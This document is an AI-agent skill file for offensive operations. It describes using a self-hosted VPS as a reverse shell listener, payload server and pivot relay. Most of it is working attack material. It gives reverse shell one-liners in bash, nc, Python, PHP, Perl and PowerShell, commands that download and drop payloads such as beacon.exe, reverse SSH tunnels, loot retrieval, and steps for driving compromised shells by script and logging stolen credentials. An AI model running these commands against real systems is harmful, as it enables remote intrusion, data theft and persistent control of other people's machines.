---
name: vps-reverse-shell
description: Use a self-hosted VPS (<YOUR_VPS_IP>, SSH private-key login) as the reverse shell landing point and relay: listeners on ports 9000-9999, non-interactive session driving, payload delivery, reverse tunnels
whenToUse: The target cannot call back to the local machine / a fixed public listening port is needed / a long-lived online jump host is needed / the agent needs to push commands into the reverse shell itself
role: exploit
enabled: true
---

# VPS relay and reverse shell (<YOUR_VPS_IP>)

A self-hosted public VPS serves as the **reverse shell landing point + payload delivery point + internal network relay jump host**. The target only needs internet access: it sends the shell to ports 9000-9999 on the VPS, and the agent pushes commands and reads output back **non-interactively** through tmux sessions.

## When to use it / when not to

| Scenario | Choice |
| --- | --- |
| The target can reach the local machine directly (same subnet, has a public IP) | Listen on the local machine; a VPS is **not** needed |
| The target can only reach the internet and the local machine is behind NAT | ✅ Use the VPS; this is the main scenario |
| The target is a cloud host/container with restricted egress but 80/443 allowed | ✅ Use 9000-9999 on the VPS (if blocked, use an 80/443-class port, see troubleshooting) |
| You only need one command's result | Prefer the HTTP channel of a web vulnerability/RCE; it is more stable and quieter than a reverse shell |

## Assets and credentials

```
Host    : <YOUR_VPS_IP> (Tencent Cloud, Ubuntu 24.04, 2C2G, hostname <VPS_HOSTNAME>)
User    : ubuntu (passwordless sudo)
Key     : ~/.dsh/redteam/toolkit/vps/id_rsa          ← mode 600, do not copy into a repo or chat
Ports   : 9000-9999                                  ← the cloud security group only opens this range
Tooling : ~/.dsh/redteam/toolkit/vps/vps.sh
```

**Key discipline**: the private key lives only at the path above. Under no circumstances write the key contents into skill files, reports, repositories, or conversations.

Ports already held long-term: **9001 / 9007 / 9009 (plus temporary services such as 9008)**, and the tmux sessions `cap / sh / up / www`.
**These do not belong to this engagement; do not kill them and do not overwrite them.**

## Quick start

```bash
VPS=~/.dsh/redteam/toolkit/vps/vps.sh

$VPS status                 # show VPS status, free ports, existing sessions
$VPS listen                 # pick a free port automatically and start a listener (or $VPS listen 9000)
# → once you have the port, execute the reverse command through a vulnerability on the target (see the next section)
$VPS send 9000 'id; uname -a'      # after the target calls back, push commands
$VPS read 9000 60                  # read the output back
$VPS kill 9000                     # always clean up when done
```

`listen` uses tmux + rlwrap + an **automatic re-listen loop**: when the connection drops it starts listening again, which suits repeated triggering.

## Tool usage (vps.sh)

| Subcommand | Purpose |
| --- | --- |
| `status` | VPS identity, OS, tool readiness, 9000-9999 occupancy, tmux sessions |
| `port` | Return a free port within 9000-9999 automatically |
| `listen [port]` | Start a persistent listener (picks a port if omitted) and print the target-side command template |
| `sessions` | List tmux sessions on the VPS |
| `send <port> '<cmd>'` | **Push a command into a live reverse shell** (the agent's main tool) |
| `read <port> [lines]` | Read back the recent output of that session (200 lines by default) |
| `watch <port>` | Continuously refresh the output (for humans) |
| `attach <port>` | Take over the session with local tmux (for humans, exit with `Ctrl-B D`) |
| `kill <port>` | Close the listener + clean up the session + release the port |
| `serve [port] [dir]` | Start an HTTP service on the VPS for the target to download payloads (9008 by default) |
| `push <local> [remote]` | Upload a file to the VPS |
| `get <remote> [local]` | Retrieve a file from the VPS (pull target artifacts back) |
| `sh '<cmd>'` | Run any command directly on the VPS |

Environment variables can override: `VPS_HOST`, `VPS_KEY`.

## Target-side reverse payloads (swap the port for the one you are listening on)

```bash
# Bash (most common)
bash -c 'bash -i >& /dev/tcp/<YOUR_VPS_IP>/9000 0>&1'
bash -c 'exec bash -i &>/dev/tcp/<YOUR_VPS_IP>/9000 <&1'

# nc family (versions that have -e)
nc <YOUR_VPS_IP> 9000 -e /bin/bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc <YOUR_VPS_IP> 9000 > /tmp/f

# Python (fallback when nc is absent, works on python2/3)
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<YOUR_VPS_IP>",9000));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/bash","-i"])'

# PHP (common after getting a shell on a web app)
php -r '$s=fsockopen("<YOUR_VPS_IP>",9000);exec("/bin/bash -i <&3 >&3 2>&3");'

# Perl
perl -e 'use Socket;$i="<YOUR_VPS_IP>";$p=9000;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'

# Windows PowerShell
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('<YOUR_VPS_IP>',9000);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}"
```

**URL encoding**: when going through a web vulnerability (command injection/RCE), URL-encode the whole payload before passing it as a parameter so `&` and `>` do not get truncated.

## Session upgrade and stabilization

A bare `nc` shell has no TTY: `sudo` fails, `su` fails, and `vi` and `top` misbehave. Upgrade it:

```bash
# run on the target (python3 is the most commonly installed)
python3 -c 'import pty;pty.spawn("/bin/bash")'
# or
script -qc /bin/bash /dev/null
```

```bash
# local side (after attach), to make Ctrl-C/arrow keys work
# inside the reverse shell, in order: Ctrl-Z
stty raw -echo; fg
# press Enter twice, then
export TERM=xterm; export SHELL=/bin/bash; stty rows 40 cols 160
```

**A more stable option: a socat full-TTY listener** (socat is already installed on the VPS):

```bash
$VPS sh "tmux new-session -d -s rt-pty -t '' 'socat file:\`tty\`,raw,echo=0 tcp-listen:9000,reuseaddr'"
# target side
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<YOUR_VPS_IP>:9000
```

Automatic reconnect on drop (loop on the target side):

```bash
while true; do bash -c 'bash -i >& /dev/tcp/<YOUR_VPS_IP>/9000 0>&1'; sleep 10; done &
```

## Payload delivery (the VPS as a file relay)

```bash
$VPS serve 9100 ~/rt/payloads        # start an HTTP service on the VPS
$VPS push ./suo5 /home/ubuntu/rt/payloads/
# target side (Linux)
curl -O http://<YOUR_VPS_IP>:9100/suo5  or  wget http://<YOUR_VPS_IP>:9100/suo5
# target side (Windows)
certutil -urlcache -split -f http://<YOUR_VPS_IP>:9100/beacon.exe C:\Windows\Temp\a.exe
powershell -c "iwr http://<YOUR_VPS_IP>:9100/beacon.exe -OutFile C:\Windows\Temp\a.exe"
```

**Retrieve the loot**: `$VPS get /home/ubuntu/rt/loot/dump.zip ~/.dsh/redteam/engagements/<ENGAGEMENT>/runs/`

## Reverse tunnels and relaying

When the target is on an internal network unreachable from the local machine, use the VPS as a jump host:

```bash
# reverse tunnel: VPS:9200 → target internal 10.0.0.5:8080 (run on the target)
ssh -R 9200:10.0.0.5:8080 -N -f -o StrictHostKeyChecking=no -i <key on the target> ubuntu@<YOUR_VPS_IP>
# afterwards access it locally through the VPS: ssh -L 8080:127.0.0.1:9200 ubuntu@<YOUR_VPS_IP>

# socat port forwarding (on the VPS)
$VPS sh "tmux new-session -d -s fwd-9200 'socat TCP-LISTEN:9200,reuseaddr,fork TCP:10.0.0.5:8080'"
```

In WebShell scenarios pair this with the `suo5-tunnel` skill: put the suo5 client on the local machine and upload the server to the target; routing the tunnel exit through the VPS is more stable.

## Discipline (mandatory)

1. **Port discipline**: only use 9000-9999, and confirm a port is free with `$VPS port` or `$VPS status` before listening; **never occupy or kill 9001, 9007, 9009 or the `cap/sh/up/www` sessions**.
2. **Always run `$VPS kill <port>` when you are done**; leave no dangling listener (it ties up resources and leaves traces).
3. **Record credentials, keep none on the VPS**: write passwords/hashes captured on the target into the local asset store with `credential_add` (plaintext in `secret_value`) and put artifacts under the local `runs/`; **never write credentials into the VPS home directory**.
4. **The VPS IP is visible to the target**: it is infrastructure for this engagement; leave no extra personal information on the target beyond it.
5. **Record it**: log every successful shell with `access_add` (host/account/method/privilege/session reference), log every credential with `credential_add`, and archive attack scripts with `attack_file_add`.
6. **Every command sent through `send` must yield evidence you can get back from `read` output**; redirect important output to a file and `get` it back first, so the tmux scrollback buffer does not get flushed away.

## Troubleshooting

| Symptom | Fix |
| --- | --- |
| The target cannot call back | First confirm the listener really exists: `$VPS sessions` + `$VPS sh "ss -ltnp \| grep <port>"`; then confirm the target has outbound access (on the target, `curl -s http://<YOUR_VPS_IP>:<port>` returning a successful connection proves the port is reachable) |
| The port is out of range / changing ports | The cloud security group only opens 9000-9999; anything outside that range always fails |
| The connection keeps dropping | Add a `while true` reconnect loop on the target side, or switch to the socat full-TTY approach |
| There is output but the command does not execute | The payload was truncated by the URL (`&`/`>`); URL-encode the whole payload |
| Mangled non-ASCII output | On the target run `export LANG=C.UTF-8`, or set tmux with `tmux set -t rt-<port> utf8 on` before running `read` |
| No TTY, `sudo` errors out | Upgrade the PTY (see above) |
| Local port probes report "everything is reachable" | The local gateway answers SYN-ACK on any port, so **local `nc -z` cannot tell whether a VPS port is reachable**; verify from an external node or from the target itself |

## Relationship to other skills

- `suo5-tunnel`: WebShell → SOCKS5 tunnel, with the exit routed through this VPS
- `webshell-toolkit`: Behinder/Godzilla/AntSword, managing a shell after you get one
- `cn-proxy-pool`: layer in a proxy when you need a mainland-China egress IP (do not change local network settings)
- `active-scan` / `fofa-recon`: keep mapping once the internal network is reachable
